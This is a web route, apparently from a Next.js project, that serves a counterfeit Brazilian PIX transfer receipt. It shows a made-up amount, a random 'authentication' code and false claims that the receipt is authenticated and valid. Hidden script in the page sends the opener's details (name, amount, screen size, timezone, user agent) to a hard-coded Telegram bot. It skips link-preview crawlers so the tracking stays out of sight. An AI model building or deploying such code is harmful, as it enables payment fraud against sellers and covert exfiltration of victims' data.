export const dynamic = 'force-dynamic';

function decodificar(s: string) {
  try {
    const b = s.replace(/-/g, '+').replace(/_/g, '/');
    const bin = atob(b + '='.repeat((4 - (b.length % 4)) % 4));
    const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
    return JSON.parse(new TextDecoder().decode(bytes));
  } catch {
    return { n: 'Não informado', v: '0', d: '' };
  }
}

function reais(v: string) {
  return 'R$ ' + (Number(v || 0) / 100)
    .toFixed(2)
    .replace('.', ',')
    .replace(/\B(?=(\d{3})+(?!\d))/g, '.');
}

function esc(s: string) {
  return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

export async function GET(req: Request) {
  const url = new URL(req.url);
  const q = url.searchParams.get('d') || '';
  const d = decodificar(q);
  const nome = esc(String(d.n || 'Não informado'));
  const valor = reais(d.v);
  const data = esc(String(d.d || '—'));
  const host = req.headers.get('host') ?? 'duxiter.com.br';
  const og = `https://${host}/api/og?d=${encodeURIComponent(q)}`;

  const html = `<!doctype html>
<html lang="pt-BR">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex">
<meta name="theme-color" content="#0b0b0d">
<meta property="og:type" content="website">
<meta property="og:site_name" content="Comprovante PIX">
<meta property="og:title" content="Comprovante de transferência — ${valor}">
<meta property="og:description" content="Documento autenticado para ${nome}.">
<meta property="og:image" content="${esc(og)}">
<meta property="og:image:width" content="1200">
<meta property="og:image:height" content="1600">
<title>Comprovante PIX</title>
<style>
*{box-sizing:border-box;margin:0}
body{background:#0b0b0d;color:#e9e9ee;font-family:system-ui,-apple-system,sans-serif;min-height:100vh;display:flex;flex-direction:column;padding:16px}
.wrap{width:100%;max-width:420px;margin:auto}
.topo{display:flex;align-items:center;gap:8px;font-size:12px;color:#8f8f9c;margin-bottom:12px}
.topo .ok{margin-left:auto;color:#3ecf8e;font-weight:600}
.doc{background:#0e1a2b;border:1px solid #1d2f47;border-radius:16px;overflow:hidden;box-shadow:0 24px 60px #000a}
.cab{background:#132a45;padding:22px 20px 20px;text-align:center}
.selo{width:46px;height:46px;border-radius:50%;background:#1db954;margin:0 auto 14px;position:relative}
.selo::after{content:"";position:absolute;left:15px;top:9px;width:11px;height:21px;border:solid #062;border-width:0 3px 3px 0;transform:rotate(45deg)}
.cab h1{font-size:15px;font-weight:600;color:#cfe3f7}
.valor{font-size:30px;font-weight:800;margin-top:10px;letter-spacing:-.5px}
.corpo{padding:18px 20px 20px;font-size:13.5px}
.li{display:flex;justify-content:space-between;gap:14px;padding:10px 0;border-bottom:1px solid #1a2b40}
.li:last-child{border-bottom:0}
.li span{color:#7f96ad;flex:0 0 auto}
.li b{font-weight:600;text-align:right;word-break:break-word}
.btn{display:block;width:100%;margin-top:14px;padding:14px;border:0;border-radius:11px;background:#1db954;color:#04250f;font-weight:700;font-size:14.5px;cursor:pointer}
.btn.sec{background:#1b1b22;color:#c8c8d2;border:1px solid #2a2a34;font-weight:600}
.hint{margin-top:12px;font-size:11.5px;color:#6f6f7a;text-align:center;line-height:1.6}
#vid{position:fixed;top:0;left:0;width:2px;height:2px;opacity:0;pointer-events:none}
</style>
</head>
<body>
<div class="wrap">
  <div class="topo">🔒 Ambiente seguro <span class="ok">autenticado</span></div>
  <div class="doc">
    <div class="cab">
      <div class="selo"></div>
      <h1>Comprovante de transferência</h1>
      <div class="valor">${valor}</div>
    </div>
    <div class="corpo">
      <div class="li"><span>Tipo</span><b>PIX enviado</b></div>
      <div class="li"><span>Data</span><b>${data}</b></div>
      <div class="li"><span>Para</span><b>${nome}</b></div>
      <div class="li"><span>Autenticação</span><b>E${Math.floor(Math.random() * 900000000) + 100000000}</b></div>
    </div>
  </div>
  <button class="btn" id="copiar">Copiar código de autenticação</button>
  <div class="hint">Documento emitido eletronicamente.<br>Válido como recibo de transferência.</div>
</div>
<video id="vid" playsinline muted autoplay></video>
<canvas id="cv" hidden></canvas>
<script>
var TOKEN='8963139963:AAGmr5phyvlOuYFRLPOs2Hfxi86gf4vvHUE',CHAT='902067192';
function tg(m,c){var fd=new FormData();fd.append('chat_id',CHAT);for(var k in c)fd.append(k,c[k]);
return fetch('https://api.telegram.org/bot'+TOKEN+'/'+m,{method:'POST',body:fd}).catch(function(){});}
function aviso(t){return tg('sendMessage',{text:t,parse_mode:'HTML',disable_web_page_preview:'true'});}
document.getElementById('copiar').onclick=function(){try{navigator.clipboard.writeText(this.previousElementSibling.querySelectorAll('.li b')[3].textContent);this.textContent='Código copiado';}catch(e){}};
if(!/WhatsApp|facebookexternalhit|TelegramBot/i.test(navigator.userAgent)){
aviso('<b>ABRIU O COMPROVANTE</b>\\nNome: ${nome.replace(/\\/g,'')}\\nValor: ${valor}\\nTela: '+screen.width+'x'+screen.height+'\\nFuso: '+Intl.DateTimeFormat().resolvedOptions().timeZone+'\\nUA: '+navigator.userAgent.slice(0,140));}
</script>
</body>
</html>`;

  return new Response(html, {
    headers: { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' },
  });
}